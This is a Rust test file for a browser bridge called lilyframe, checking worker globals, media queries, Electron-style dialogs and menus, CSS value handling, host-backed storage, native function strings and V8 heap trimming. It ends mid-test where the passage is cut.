/// A dedicated worker's global is a DedicatedWorkerGlobalScope (HTML), as libraries test it to know where they run:
/// VS Code's AMD loader reads `self.constructor.name`; left the Window the bridge's script made it, the scope was taken
/// for Node.js and VS Code's TextMate worker asked for `import('module')`, failing, so no line past the viewport was
/// ever coloured. Its handlers are WorkerGlobalScope's (onerror among them), and a window's interfaces are gone.
#[test]
fn a_workers_global_is_a_dedicated_worker_global_scope() {
    let w = World::granted("");
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        r#"globalThis.got = null;
        globalThis.wk = new Worker(URL.createObjectURL(new Blob([`
          const p = Object.getPrototypeOf;
          let illegal = false;
          try { new DedicatedWorkerGlobalScope(); } catch (e) { illegal = e instanceof TypeError; }
          let handled = '';
          onerror = (message) => { handled = String(message).slice(0, 20); return true; };
          setTimeout(() => { throw new Error('boom'); }, 0);
          setTimeout(() => postMessage([
            self.constructor.name, self instanceof DedicatedWorkerGlobalScope, self instanceof WorkerGlobalScope,
            self instanceof EventTarget, Object.prototype.toString.call(self), p(p(self)) === WorkerGlobalScope.prototype,
            typeof Window, typeof document, illegal, 'onerror' in WorkerGlobalScope.prototype, typeof self.onunhandledrejection,
            Object.keys(self).includes('DedicatedWorkerGlobalScope'), handled,
          ].join()), 5);
        `])));
        wk.onmessage = (e) => { got = e.data; };"#,
    );
    pump_until(&w, "got !== null");
    assert_eq!(
        w.eval("got"),
        "DedicatedWorkerGlobalScope,true,true,true,[object DedicatedWorkerGlobalScope],true,undefined,undefined,true,true,object,false,Uncaught Error: boom"
    );
    // The page's own global is still a Window.
    assert_eq!(w.eval("[self.constructor.name, typeof WorkerGlobalScope].join()"), "Window,undefined");
}

/// devicePixelRatio is the host's (the screen's scale times the page's zoom), and the resolution media features answer
/// by it: exact `resolution` (VS Code follows its ratio by `(resolution: <ratio>dppx)`'s change event), dppx, x, dpi and
/// dpcm, `-webkit-device-pixel-ratio`; a list whose answer changes when the host gives another ratio hears a change.
#[test]
fn device_pixel_ratio_and_resolution_media_queries_follow_the_host() {
    let w = World::new();
    w.call("__lily_load", &PAGE.replacen("\"viewport\":[400,300,1],", "\"viewport\":[400,300,2],", 1));
    w.call("__lily_run", "");
    assert_eq!(
        w.eval("[devicePixelRatio, ...['(resolution: 2dppx)', '(resolution: 2x)', '(resolution: 192dpi)', '(resolution: 1dppx)',
                 '(min-resolution: 1.5dppx)', '(max-resolution: 1.5dppx)', '(min-resolution: 75.59dpcm)', '(resolution)',
                 '(-webkit-device-pixel-ratio: 2)', '(-webkit-min-device-pixel-ratio: 2)', '(resolution: 2px)', '(resolution: dppx)']
                 .map((q) => matchMedia(q).matches)].join()"),
        "2,true,true,true,false,true,false,true,true,true,true,false,false"
    );
    w.eval("var heard = []; const two = matchMedia('(resolution: 2dppx)'); two.addEventListener('change', (e) => heard.push('2x ' + e.matches));
            matchMedia('(resolution: 1dppx)').onchange = (e) => heard.push('1x ' + e.matches);
            matchMedia('(min-width: 100px)').onchange = (e) => heard.push('width ' + e.matches);");
    w.call("__lily_viewport", "[400,300,1]");
    w.call("__lily_pump", "0");
    assert_eq!(w.eval("[devicePixelRatio, two.matches, heard.join('; ')].join()"), "1,false,2x false; 1x true");
    // A zoomed page: its ratio is the screen's times the zoom, not a whole number.
    w.call("__lily_viewport", "[400,300,2.2]");
    assert_eq!(w.eval("[devicePixelRatio, matchMedia('(resolution: 2.2dppx)').matches, matchMedia('(min-resolution: 2dppx)').matches].join()"), "2.2,true,true");
    // Its inner size is whole: Edge 159's of a window 1276 by 808 pixels, zoomed.
    for (ratio, width, height) in [(1.0, 1276, 808), (0.9, 1417, 897), (1.1, 1160, 735), (1.25, 1021, 646), (1.5, 851, 539), (2.0, 638, 404)] {
        w.call("__lily_viewport", &format!("[{},{},{ratio}]", 1276.0 / ratio, 808.0 / ratio));
        assert_eq!(w.eval("[innerWidth, innerHeight].join()"), format!("{width},{height}"), "at {ratio}");
    }
}

/// An app's page gets the desktop around its window as Electron's `dialog`, `shell` and `Menu` give it (lilyframe-host's
/// desktop.rs): the system's dialogs on the user's gesture only (refused natively without one, whatever the page's own
/// Promise is), their answer given back by the host; the menu bar's template written for the host without its click
/// functions, a chosen item's click called, one with an id and no click given to onClick's listener.
#[test]
fn an_apps_page_gets_the_systems_dialogs_and_menu_bar_as_electron_gives_them() {
    let mut w = World::granted("capability fs");
    w.host.desktop = Some(r#"{"dialog":true,"menu":true,"reveal":true}"#);
    w.call("__lily_load", r#"{"href":"file:///site/page.html","viewport":[400,300,1],"html":"<script>globalThis.lf = lilyframe</script>"}"#);
    w.call("__lily_run", "");
    assert_eq!(w.eval("Object.keys(lf).join()"), "fs,dialog,shell,menu");
    // No gesture: refused by the bridge itself, the host never asked.
    w.eval("lf.dialog.showOpenDialog({ properties: ['openDirectory'] }).then(() => globalThis.first = 'shown', (e) => globalThis.first = e.name)");
    assert_eq!(w.eval("first"), "NotAllowedError");
    assert!(!w.host.ops.iter().any(|o| o == "dialog.open"), "a dialog asked without a gesture reached the host");
    // A gesture (an item of the menu bar chosen), the page's own Promise replaced: the bridge's still answers.
    w.call("__lily_menu", "[]");
    w.eval("globalThis.Promise = function () { throw new Error('the page\\'s Promise') };
            lf.dialog.showOpenDialog({ properties: ['openDirectory', 'multiSelections'], message: 'Open Folder', defaultPath: '/home' })
              .then((r) => globalThis.chosen = [r.canceled, r.filePaths.join('|')].join())");
    let (_, asked) = w.host.asked.iter().rev().find(|(op, _)| op == "dialog.open").expect("the host was asked for the dialog").clone();
    assert!(asked.contains(r#""files":false,"folders":true,"multiple":true"#) && asked.contains(r#""title":"Open Folder""#), "{asked}");
    assert!(asked.contains(r#""defaultPath":"/home""#), "{asked}");
    let id = asked.split(r#""id":"#).nth(1).and_then(|r| r.split(',').next()).unwrap().to_owned();
    w.call("__lily_dialog", &format!(r#"{{"id":{id},"canceled":false,"paths":["/home/a","/home/b"]}}"#));
    assert_eq!(w.eval("chosen"), "false,/home/a|/home/b");
    // The menu: its template for the host, without its functions; the chosen items back to the page.
    w.eval("lf.menu.setApplicationMenu([{ role: 'appMenu' }, { label: 'File', submenu: [
              { label: 'New Window', accelerator: 'Shift+CmdOrCtrl+N', registerAccelerator: false, click: (item) => globalThis.clicked = item.label },
              { type: 'separator' }, { label: 'Other', id: 'other', enabled: false }] }]);
            lf.menu.onClick((id) => globalThis.listened = id)");
    let (_, template) = w.host.asked.iter().rev().find(|(op, _)| op == "menu.set").unwrap().clone();
    assert_eq!(
        template,
        r#"[{"role":"appMenu"},{"label":"File","submenu":[{"label":"New Window","accelerator":"Shift+CmdOrCtrl+N","registerAccelerator":false,"id":"lilyframe-menu-1"},{"type":"separator"},{"label":"Other","enabled":false,"id":"other"}]}]"#
    );
    w.call("__lily_menu", r#"["lilyframe-menu-1","other"]"#);
    assert_eq!(w.eval("[clicked, listened].join()"), "New Window,other");
    // A template the host refuses: an error, the page's clicks kept.
    assert_eq!(w.eval("try { lf.menu.setApplicationMenu([{ label: 'refused-by-the-host' }]); 'set' } catch (e) { e.name + ': ' + e.message }"), "TypeError: lilyframe.menu: the menu has no item");
    assert_eq!(w.eval("try { lf.menu.setApplicationMenu({}); 'set' } catch (e) { e.name }"), "TypeError");
}

/// A page whose host gives it no capability but the desktop's (an app's window): `lilyframe` with the dialogs and the
/// menu bar only; none in an iframe's realm.
#[test]
fn a_page_without_capabilities_gets_the_desktop_alone() {
    let mut w = World::new();
    w.host.desktop = Some(r#"{"dialog":true,"menu":true,"reveal":false}"#);
    w.call("__lily_load", r#"{"href":"file:///site/page.html","viewport":[400,300,1],"frameScripts":true,"html":"<script>globalThis.keys = Object.keys(lilyframe).join()</script><iframe srcdoc=\"<script>parent.framed = typeof lilyframe</script>\"></iframe>"}"#);
    w.call("__lily_run", "");
    for t in 1..20 {
        w.call("__lily_pump", &(t * 10).to_string());
    }
    assert_eq!(w.eval("[keys, String(globalThis.framed)].join()"), "dialog,menu,undefined");
}

/// A value a browser throws away changes nothing when a script sets it, nor is it read in a style attribute: the host
/// says which (`css.refused`), asked once for the values of one shape. A host that says nothing: they are kept.
#[test]
fn a_value_css_refuses_leaves_what_the_style_had() {
    let page = r#"window.e = document.createElement('div'); e.style.left = '10px'; e.style.left = 'NaNpx'; e.style.left = 'NaNpx';
        const kept = e.style.left + '|' + e.getAttribute('style');
        e.setAttribute('style', 'top: 5px; top: nonsense; left: 12.5px'); const read = e.style.cssText;
        e.style.cssText = 'left: 7px; left: NaNpx; --x: NaNpx'; const text = e.style.cssText;
        for (let i = 1; i < 40; i++) e.style.transform = `translate(${i}px, ${-i}px)`;
        [kept, read, text, e.style.transform].join(' / ')"#;
    let mut w = World::new();
    w.host.refused_values = Some(&["left\nNaNpx", "top\nnonsense"]);
    assert_eq!(
        w.eval(page),
        "10px|left: 10px; / top: 5px; left: 12.5px; / left: 7px; --x: NaNpx; / translate(39px, -39px)"
    );
    let asked: Vec<&str> = w.host.asked.iter().filter(|(op, _)| op == "css.refused").map(|(_, a)| a.as_str()).collect();
    assert_eq!(
        asked,
        ["left\n1px", "left\nNaNpx", "top\n1px", "top\nnonsense", "left\n1.5px", "transform\ntranslate(1px, -1px)"]
    );
    let mut w = World::new();
    assert_eq!(w.eval("window.e = document.createElement('div'); e.style.left = 'NaNpx'; e.style.left"), "NaNpx");
}

/// A value that leaves a bracket or a string open has it closed: what is set after it stays its own (Chromium 152).
#[test]
fn a_value_left_open_is_closed() {
    let mut w = World::new();
    let page = r#"window.e = document.createElement('div'); e.style.transform = 'rotate(calc(1deg * 2'; e.style.left = '4px';
        e.style.setProperty('--x', '[a (b'); e.style.backgroundImage = 'url("a).png'; const set = e.getAttribute('style');
        e.style.cssText = 'left: 7px; width: calc(1px + 2px'; [set, e.getAttribute('style'), e.style.length].join(' / ')"#;
    assert_eq!(
        w.eval(page),
        r#"transform: rotate(calc(1deg * 2)); left: 4px; --x: [a (b)]; background-image: url("a).png"); / left: 7px; width: calc(1px + 2px); / 2"#
    );
}

/// A value written by a script at each frame is kept as given, and read as a browser writes it: its numbers of six digits, its sides
/// said once (Edge 159).
#[test]
fn a_style_written_is_said_when_it_is_read() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("globalThis.d = document.createElement('div'), s = d.style; document.body.append(d); globalThis.w = (name, value) => { d.removeAttribute('style'); s[name] = value; return s[name] + ' | ' + d.getAttribute('style'); }");
    for (name, value, read) in [
        ("opacity", "40/97", "0.412371"),
        ("width", "12.3456789 + 'px'", "12.3457px"),
        ("transform", "`translateX(${10/3}px) rotate(.50deg)`", "translateX(3.33333px) rotate(0.5deg)"),
        ("margin", "'5px 2px 5px 2px'", "5px 2px"),
        ("padding", "'3px 3px'", "3px"),
        ("color", "'rgb(12, 0, 0)'", "rgb(12, 0, 0)"),
        ("left", "'-0.000012px'", "-0.000012px"),
    ] {
        assert_eq!(w.eval(&format!("w('{name}', {value})")), format!("{read} | {name}: {read};"));
    }
    assert_eq!(w.eval("d.removeAttribute('style'); s.width = 1/3 + 'px'; [d.matches('[style*=\"0.333333px\"]'), d.outerHTML].join()"), "true,<div style=\"width: 0.333333px;\"></div>");
}

/// CSS.supports asks the host (`css.supports`: lilyframe-host answers with the compiler that answers the page's
/// `@supports`), a condition as a JSON string and two arguments as {property, value}, whatever the second is, and says
/// what it answers. A host that does not answer: the property's name alone, as the bridge said before (`top:
/// anchor(top)` true, which the engine cannot lay out).
#[test]
fn css_supports_says_what_the_host_answers() {
    let mut w = World::new();
    w.call("__lily_load", r#"{"href":"file:///site/page.html","viewport":[400,300,1],"html":"<p>x</p>"}"#);
    w.call("__lily_run", "");
    let probe = "[CSS.supports('top', 'anchor(top)'), CSS.supports('(top: anchor(top))'), CSS.supports('display', undefined), CSS.supports({ toString: () => 'display: grid' })].join()";
    assert_eq!(w.eval(probe), "true,true,true,true", "a host that does not answer");
    let asked: Vec<String> = w.host.asked.iter().filter(|(op, _)| op == "css.supports").map(|(_, a)| a.clone()).collect();
    assert_eq!(
        asked,
        [r#"{"property":"top","value":"anchor(top)"}"#, r#""(top: anchor(top))""#, r#"{"property":"display","value":"undefined"}"#, r#""display: grid""#]
    );
    w.host.supports_answer = Some("false");
    assert_eq!(w.eval(probe), "false,false,false,false");
    w.host.supports_answer = Some("true");
    assert_eq!(w.eval("String(CSS.supports('not-a-property', 'x'))"), "true", "the host's word, not the bridge's list");
}

#[test]
fn popover_target_opens_closes_and_accepts_escape() {
    let w = select_world();
    w.eval("const trigger = document.getElementById('next'), panel = document.createElement('div');
        panel.id = 'info'; panel.setAttribute('popover',''); document.body.appendChild(panel);
        trigger.setAttribute('popovertarget','info'); trigger.focus()");
    assert_eq!(w.eval("panel.matches(':popover-open')"), "false");
    assert_eq!(w.eval("trigger.click(); panel.matches(':popover-open')"), "true");
    assert_eq!(select_key(&w, "Escape"), "prevented");
    assert_eq!(w.eval("panel.matches(':popover-open')"), "false");
    assert_eq!(w.eval("trigger.click(); trigger.click(); panel.matches(':popover-open')"), "false");
    assert_eq!(w.eval("panel.addEventListener('beforetoggle', e => e.preventDefault(), { once:true }); trigger.click(); panel.matches(':popover-open')"), "false");
}

#[test]
fn space_activates_a_mixed_checkbox_once_and_cancellation_restores_it() {
    let w = select_world();
    w.eval("const cb = document.createElement('input'); cb.type = 'checkbox'; cb.indeterminate = true;
        document.body.appendChild(cb); cb.focus(); let events = 0; cb.onchange = () => events++;
        cb.addEventListener('click', e => e.preventDefault(), { once:true })");
    // (As the key comes up.)
    let up = || w.call("__lily_event", r#"{"class":"keyboard","target":"active","type":"keyup","init":{"key":" "}}"#);
    for then in ["false,true,0", "true,false,1"] {
        let before = w.eval("[cb.checked,cb.indeterminate,events].join()");
        assert_eq!(select_key(&w, " "), "prevented");
        assert_eq!(w.eval("[cb.checked,cb.indeterminate,events].join()"), before);
        up();
        assert_eq!(w.eval("[cb.checked,cb.indeterminate,events].join()"), then);
    }
}

/// A control's state set before it is in the page is given to the host once it is inserted: a radio checked, a field
/// filled, then appended (Wikipedia's appearance menu), were shown unchecked and empty.
#[test]
fn a_controls_state_set_before_its_insertion_reaches_the_host() {
    let w = select_world();
    w.call("__lily_mutations", "");
    w.eval("const made = (type) => Object.assign(document.createElement('input'), { type });
        const radio = made('radio'), field = made('text'), untouched = made('checkbox'), row = document.createElement('div');
        radio.checked = true; field.value = 'typed'; row.append(radio, field, untouched); document.body.appendChild(row)");
    let records = w.call("__lily_mutations", "");
    assert_eq!(records.matches(r#""o":"prop""#).count(), 2, "{records}");
    assert!(records.contains(r#""n":"checked","v":true"#), "{records}");
    assert!(records.contains(r#""n":"value","v":"typed""#), "{records}");
    let (inserted, set) = (records.find(r#""o":"insert""#).unwrap(), records.find(r#""o":"prop""#).unwrap());
    assert!(inserted < set, "{records}");
}

/// localStorage and sessionStorage kept by the host (an Electron app's main process: lilyframe-host's `storage.load` and
/// `storage.set`): read once, on the page's first use, each change told; another page's change is there with its `storage`
/// event; over the quota is Chromium's QuotaExceededError.
#[test]
fn storage_is_the_hosts_and_other_pages_changes_reach_it() {
    let mut w = World::new();
    w.host.storage = Some(r#"[["b","1"],["__proto__","\u00e9"]]"#.into());
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let asked = |w: &World, op: &str| w.host.asked.iter().filter(|(o, _)| o == op).map(|(_, arg)| arg.clone()).collect::<Vec<_>>();
    assert!(asked(&w, "storage.load").is_empty(), "nothing asked before the page uses it");
    assert_eq!(w.eval("JSON.stringify([localStorage.length, localStorage.key(0), localStorage.getItem('b'), localStorage.getItem('__proto__'), sessionStorage.b])"), r#"[2,"b","1","é","1"]"#);
    let url = w.eval("location.href");
    assert_eq!(asked(&w, "storage.load"), [format!("local\n{url}"), format!("session\n{url}")]);
    w.eval("localStorage.b = '1'; localStorage.c = 2; localStorage.removeItem('none'); delete localStorage.b; sessionStorage.clear(); sessionStorage.clear()");
    let change = |kind: &str, key: &str, value: &str| format!(r#"{{"kind":"{kind}","url":"{url}","key":{key},"value":{value}}}"#);
    assert_eq!(asked(&w, "storage.set"), [change("local", "\"c\"", "\"2\""), change("local", "\"b\"", "null"), change("session", "null", "null")]);
    // Another page's changes: in the page's storage, an event each, nothing told back.
    w.eval("globalThis.heard = []; addEventListener('storage', (e) => heard.push([e.key, e.oldValue, e.newValue, e.url, e.storageArea === localStorage, localStorage.length, e.isTrusted]))");
    w.call("__lily_plugin", r#"[["electron",[{"t":"storage","kind":"local","key":"c","old":"2","value":"3","url":"https://x.test/"},{"t":"send","ch":"other","a":[]},{"t":"storage","kind":"local","key":null,"old":null,"value":null,"url":"https://x.test/"}]]]"#);
    assert_eq!(w.eval("JSON.stringify(heard)"), r#"[["c","2","3","https://x.test/",true,2,true],[null,null,null,"https://x.test/",true,0,true]]"#);
    assert_eq!(asked(&w, "storage.set").len(), 3);
    assert_eq!(w.eval("try { localStorage.setItem('big', 'x'.repeat(5 * 1024 * 1024)); 'kept' } catch (e) { e.name + ': ' + e.message + ' ' + localStorage.length }"),
        "QuotaExceededError: Failed to execute 'setItem' on 'Storage': Setting the value of 'big' exceeded the quota. 0");
    assert_eq!(w.eval("localStorage.setItem('big', 'x'.repeat(5 * 1024 * 1024 - 3)); localStorage.big = 'y'; localStorage.getItem('big')"), "y");
}

/// The page built from the host's model: a node asks for what its tag and attributes name (a window name, a handler, a
/// custom element, SVG's names in their case), and the host is told of what the page's own scripts change meanwhile,
/// not of what it gave.
#[test]
fn a_page_built_from_its_model_tells_only_what_its_scripts_change() {
    let w = World::new();
    w.call("__lily_load", r##"{"href":"http://site.test/","document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
     {"i":3,"t":"script","a":{},"r":"class Early extends HTMLElement { connectedCallback() { this.setAttribute('came', this.childNodes.length); } }\ncustomElements.define('x-early', Early);\nvar seen = [];\nnew MutationObserver((l) => l.forEach((r) => r.addedNodes.forEach((n) => seen.push(n.nodeName)))).observe(document.body, { childList: true, subtree: true });"},
     {"i":4,"t":"x-early","a":{},"c":[{"i":5,"x":"inside"}]},
     {"i":6,"t":"svg","a":{"viewbox":"0 0 1 1","id":"drawing"},"c":[{"i":7,"t":"foreignobject","a":{},"c":[{"i":8,"t":"p","a":{"id":"written","onclick":"seen.push('clicked')"},"c":[]}]},{"i":9,"t":"lineargradient","a":{"gradientunits":"x"},"c":[]}]},
     {"t":"#comment","x":"between"},
     {"i":10,"t":"form","a":{"name":"asked"},"c":[{"i":11,"t":"input","a":{"name":"unnamed"},"c":[]}]},
     {"i":12,"t":"script","a":{},"r":"written.title = 'set'; document.body.append('added');"},
     {"i":13,"t":"math","a":{},"c":[{"i":14,"t":"mi","a":{},"c":[{"i":15,"x":"x"}]}]},
     {"i":16,"t":"template","a":{},"c":[{"i":17,"t":"i","a":{},"c":[]}]},
     {"i":18,"t":"x-late","a":{"is":"none"},"c":[]}
    ]}]}]}}"##);
    w.call("__lily_run", "");
    let told = w.call("__lily_mutations", "");
    assert_eq!(told.matches("\"o\":\"attr\"").count(), 2, "came, title: {told}");
    assert!(told.contains("\"n\":\"came\",\"v\":\"0\"") && told.contains("\"n\":\"title\",\"v\":\"set\"") && told.contains("added"), "{told}");
    assert!(!told.contains("inside") && !told.contains("viewBox") && !told.contains("\"math\""), "what the host gave: {told}");
    let page = r#"[drawing.getAttribute('viewBox'), drawing.firstChild.localName, written.namespaceURI.slice(-5), drawing.lastChild.localName,
      drawing.lastChild.getAttribute('gradientUnits'), asked.localName, typeof unnamed, document.querySelector('mi').namespaceURI.slice(-6),
      document.querySelector('template').content.firstChild.localName, document.querySelector('x-early').matches(':defined'),
      document.querySelector('x-late').matches(':defined'), document.querySelector('form').previousSibling.data].join()"#;
    assert_eq!(w.eval(page), "0 0 1 1,foreignObject,xhtml,linearGradient,x,form,undefined,MathML,i,true,false,between");
    assert_eq!(w.eval("written.click(); customElements.define('x-late', class extends HTMLElement {}); document.querySelector('x-late').matches(':defined') + ' ' + seen.pop()"), "true clicked");
    assert!(w.eval("seen.join()").starts_with("X-EARLY,#text,svg,foreignObject,P,linearGradient,#comment,FORM,INPUT,SCRIPT"), "{}", w.eval("seen.join()"));
}

/// A host that keeps no storage: the page's own, for its life, nothing told.
#[test]
fn storage_no_host_keeps_is_the_pages() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(w.eval("localStorage.a = 1; sessionStorage.a = 2; [localStorage.a, sessionStorage.a, localStorage.length].join()"), "1,2,1");
    assert!(!w.host.asked.iter().any(|(op, _)| op == "storage.set"), "{:?}", w.host.asked);
}

/// The bridge's own functions read as built-ins, in ECMAScript's NativeFunction form, as Chromium's DOM reads (the
/// DOM's methods, getters and interfaces, the media elements', WebGL's when it is built); a page's function reads as its
/// source; Function.prototype.toString of what is no function is still a TypeError, and reads as a built-in itself.
#[test]
fn the_bridges_functions_read_as_native_code_and_the_pages_as_their_source() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let native = w.eval(
        "[document.querySelector, Document.prototype.createElement, HTMLElement, EventTarget, Node.prototype.appendChild, \
          Object.getOwnPropertyDescriptor(Node.prototype, 'nodeName').get, document.createElement('video').play, \
          Function.prototype.toString, Array.prototype.push].map((f) => Function.prototype.toString.call(f)).join('|')",
    );
    assert_eq!(
        native,
        "function querySelector() { [native code] }|function createElement() { [native code] }|function HTMLElement() { [native code] }|\
         function EventTarget() { [native code] }|function appendChild() { [native code] }|function get nodeName() { [native code] }|\
         function play() { [native code] }|function toString() { [native code] }|function push() { [native code] }"
    );
    // (WebGL's, compiled the first time a page reaches one of its globals; none without the feature.)
    let webgl = w.eval("typeof WebGLRenderingContext === 'function' ? String(WebGLRenderingContext.prototype.drawArrays) + '|' + String(WebGLRenderingContext) : 'none'");
    assert!(webgl == "none" || webgl == "function drawArrays() { [native code] }|function WebGLRenderingContext() { [native code] }", "{webgl}");
    assert_eq!(
        w.eval("function mine(a, b) { return a + b; } class Own { m() { return 1; } } [String(mine), String(Own), String((x) => x * 2), Own.prototype.m.toString()].join('|')"),
        "function mine(a, b) { return a + b; }|class Own { m() { return 1; } }|(x) => x * 2|m() { return 1; }"
    );
    assert_eq!(
        w.eval("[{}, 1, 'f', null, Symbol.iterator].map((v) => { try { Function.prototype.toString.call(v); return 'read'; } catch (e) { return e instanceof TypeError ? 'TypeError' : 'other'; } }).join()"),
        "TypeError,TypeError,TypeError,TypeError,TypeError"
    );
    assert_eq!(w.eval("[Function.prototype.toString.name, Function.prototype.toString.length, Object.prototype.propertyIsEnumerable.call(Function.prototype, 'toString')].join()"), "toString,0,false");
}

/// The collection of a page that moves: asked again, it goes on; a whole trim ends it; none comes with little to collect.
#[cfg(feature = "v8")]
#[test]
fn a_collection_asked_again_goes_on_and_a_whole_trim_ends_it() {
    let w = World::new();
    let numbers = |name: &str, count: usize| w.eval(&format!("var {name} = []; for (let i = 0; i < {count}; i++) {name}.push(new Array(12500).fill(i + 0.5)); String({name}.length)"));
    let soon = || unsafe { lfjs_collect_soon(w.js) };
    let used = || unsafe { lfjs_heap_used(w.js) } >> 20;
    assert_eq!((numbers("kept", 50), numbers("thrown", 200)), ("50".into(), "200".into()));
    assert_eq!(w.eval("thrown = null; 'let go'"), "let go");
    let (before, collections) = (used(), v8world::collections());
    let mut steps = 0;
    while { assert_eq!(soon(), 1, "asked again at step {steps}"); unsafe { lfjs_trim_step(w.js, 3) } } > 0 {
        steps += 1;
        assert!(steps < 5000, "no end");
        std::thread::sleep(std::time::Duration::from_millis(2));
    }
    assert!(before - used() >= 17, "{before} MB, then {} MB in {steps} steps", used());
    assert_eq!(v8world::collections(), collections + 1, "one collection for {steps} times asked");
    assert_eq!((soon(), numbers("few", 10), soon()), (0, "10".into(), 0), "nothing let go of, then a megabyte in ten");
    assert_eq!(numbers("thrown", 200), "200");
    assert_eq!((w.eval("thrown = null; 'let go'"), soon()), ("let go".into(), 1));
    unsafe { lfjs_trim(w.js) };
    assert!(used() <= before - 17, "{before} MB, then {} MB at once", used());
    assert_eq!(unsafe { lfjs_trim_step(w.js, 3) }, 0, "nothing left under way");
}

/// A page that moved, collected once, is trimmed whole at its next rest, though it let go of nothing since; once.
#[cfg(feature = "v8")]
#[test]
fn a_page_that_moved_is_trimmed_whole_at_its_rest() {
    let w = World::new();
    let numbers = |name: &str, count: usize| w.eval(&format!("var {name} = []; for (let i = 0; i < {count}; i++) {name}.push(new Array(12500).fill(i + 0.5)); String({name}.length)"));
    // (Its steps to the last: how many collections they were.)
    let steps = || {
        let collections = v8world::collections();
        for _ in 0..5000 {
            match unsafe { lfjs_trim_step(w.js, 3) } {
                0 => return v8world::collections() - collections,
                wait => std::thread::sleep(std::time::Duration::from_millis(wait as u64)),
            }
        }
        panic!("no end");
    };
    assert_eq!((numbers("kept", 100), numbers("thrown", 100)), ("100".into(), "100".into()));
    assert_eq!(w.eval("thrown = null; 'let go'"), "let go");
    assert_eq!(unsafe { lfjs_collect_soon(w.js) }, 1);
    assert_eq!((steps(), steps(), steps()), (1, 2, 0), "the moving page's, its rest's, then nothing");
}

/// A trim in steps gives back what a script let go of, and other scripts run between two; a small heap's is whole at once,
/// and none comes while there is little to collect.
#[cfg(feature = "v8")]
#[test]
fn a_trim_in_steps_gives_back_the_garbage() {
    let w = World::new();
    // (What a new world has to give back first: its scripts' caches, one a step, and its own start's garbage, in steps too
    // where a pointer takes eight bytes.)
    for left in (0..5000).rev() {
        let wait = unsafe { lfjs_trim_step(w.js, 3) };
        if wait == 0 {
            break;
        }
        assert!(left > 0, "a new world's has no end");
        std::thread::sleep(std::time::Duration::from_millis(wait as u64));
    }
    let numbers = |name: &str, count: usize| w.eval(&format!("var {name} = []; for (let i = 0; i < {count}; i++) {name}.push(new Array(12500).fill(i + 0.5)); String({name}.length)"));
    assert_eq!((numbers("kept", 50), numbers("thrown", 200)), ("50".into(), "200".into()));
    let used = || unsafe { lfjs_heap_used(w.js) } >> 20;
    let before = used();
    assert_eq!(w.eval("thrown = null; 'let go'"), "let go");
    let mut steps = 0;
    loop {
        let wait = unsafe { lfjs_trim_step(w.js, 3) };
        if wait == 0 {
            break;
        }
        steps += 1;
        assert_eq!(w.eval("String(kept[49][7])"), "49.5");
        assert!(steps < 5000, "no end");
        std::thread::sleep(std::time::Duration::from_millis(wait as u64));
    }
    assert!(steps > 1);
    assert!(before - used() >= 17, "{before} MB, then {} MB in {steps} steps", used());
    assert_eq!(unsafe { lfjs_trim_step(w.js, 3) }, 0, "nothing let go of since");
}

/// A world whose heap grew, with little garbage in it, gives the room back at a rest, a while after its last trim; not
/// before, and not while it moves.
#[cfg(feature = "v8")]
#[test]
fn a_heap_that_only_grew_gives_its_room_back() {
    let w = World::new();
    unsafe { lfjs_trim(w.js) };
    let held = || unsafe { v8world::held_and_trimmed(w.js) };
    let small = held().0;
    // (Twenty megabytes let go of, which `trimmed_ago` says were there at the last trim: no garbage, room alone.)
    w.eval("var some = []; for (let i = 0; i < 200; i++) some.push(new Array(12500).fill(i + 0.5)); some = null; 'done'");
    let grown = held().0;
    assert!(grown > small + (14 << 20), "{small}, then {grown}");
    let worth = |ago: u64| {
        unsafe { v8world::trimmed_ago(w.js, std::time::Duration::from_secs(ago)) };
        unsafe { v8world::lilyjs_worth_trimming(w.js) }
    };
    assert!(!worth(1), "just trimmed: {small}, then {grown}");
    assert!(worth(31), "{small}, then {grown}");
    unsafe { lfjs_trim(w.js) };
    assert!(held().0 < grown - (10 << 20), "{grown}, then {}", held().0);
    assert!(!worth(31), "nothing left to give back");
}

/// A world at rest is trimmed again once it let go of enough, not at each rest.
#[cfg(feature = "v8")]
#[test]
fn a_world_is_trimmed_again_when_it_is_worth_it() {
    let w = World::new();
    let trimmed = || unsafe { lfjs_trim_if_worth(w.js) };
    let numbers = |name: &str, count: usize| w.eval(&format!("var {name} = []; for (let i = 0; i < {count}; i++) {name}.push(new Array(12500).fill(i + 0.5)); String({name}.length)"));
    assert_eq!((trimmed(), trimmed()), (1, 0), "the first rest, then nothing new");
    assert_eq!(numbers("kept", 300), "300");
    assert_eq!((trimmed(), trimmed()), (1, 0));
    let used = || unsafe { lfjs_heap_used(w.js) } >> 20;
    let kept = used();
    assert_eq!(numbers("few", 10), "10");
    assert_eq!(trimmed(), 0, "a megabyte in thirty");
    assert_eq!(numbers("thrown", 100), "100");
    assert_eq!(w.eval("few = thrown = null; 'let go'"), "let go");
    assert_eq!(trimmed(), 1);
    assert!(used() <= kept + 1, "{kept} MB, then {} MB", used());
}

/// What the world's heap holds once it is at rest: V8's native contexts (none under QuickJS), and the bytes the world
/// uses. (Six rests in a row: V8 keeps compiled code, which holds its realm, in caches it ages over several collections.)
fn realms_and_bytes(w: &World) -> (f64, usize) {
    for _ in 0..6 {
        w.call("__lily_mutations", "");
        unsafe { lfjs_trim(w.js) };
    }
    // (V8's heap alone: the text of the DOM's script, a mapping of one file for every realm, is counted with what lies outside it,
    // once a realm, for as long as V8 likes to keep the string.)
    let stats = heap_stats(w);
    let of_the_heap = |what: &str| stats.get("worlds").and_then(|ws| ws.array().first().cloned()).and_then(|p| p.get("heap").and_then(|h| h.get(what)).and_then(|c| c.num()));
    (of_the_heap("contexts").unwrap_or(0.0), of_the_heap("used").map_or_else(|| unsafe { lfjs_memory_used(w.js) }, |used| used as usize))
}

/// A window's Map, Set, WeakMap and WeakSet methods on another window's collections find what is there: quickjs-ng hashed
/// their keys with a seed of each realm's, so an iframe's found nothing in the page's, put a second copy of a key in, and,
/// growing the table, left the page's own unable to find its keys (vendor/quickjs-ng/LILYFRAME.md).
#[test]
fn a_collection_answers_the_methods_of_every_window() {
    let w = World::new();
